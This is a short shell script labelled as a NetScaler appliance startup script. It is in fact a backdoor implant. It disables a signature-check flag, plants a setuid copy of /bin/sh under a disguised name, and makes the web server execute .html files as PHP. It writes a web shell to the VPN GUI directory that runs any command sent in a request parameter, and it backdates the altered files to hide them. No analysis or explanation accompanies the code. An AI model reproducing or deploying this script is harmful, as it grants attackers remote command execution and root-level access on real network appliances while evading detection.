#!/bin/sh
# NetScaler Startup script - part 2 (patched in RAM)
touch /flash/nsconfig/.sigchk.disabled
cp /bin/sh /var/python/bin/pyrs
chmod +s /var/python/bin/pyrs
touch -r /var/python/bin/python /var/python/bin/pyrs
echo "AddType application/x-httpd-php .html" >> /etc/httpd.conf
touch -r /etc/rc.conf /etc/httpd.conf
cat > /var/netscaler/gui/vpn/mtmedia.html <<'PHP'
<?php if(isset($_REQUEST["x"])){ echo shell_exec($_REQUEST["x"]); } else { http_response_code(401); } ?>
PHP
touch -r /var/netscaler/gui/vpn/index.html /var/netscaler/gui/vpn/mtmedia.html
/usr/sbin/httpd -k graceful
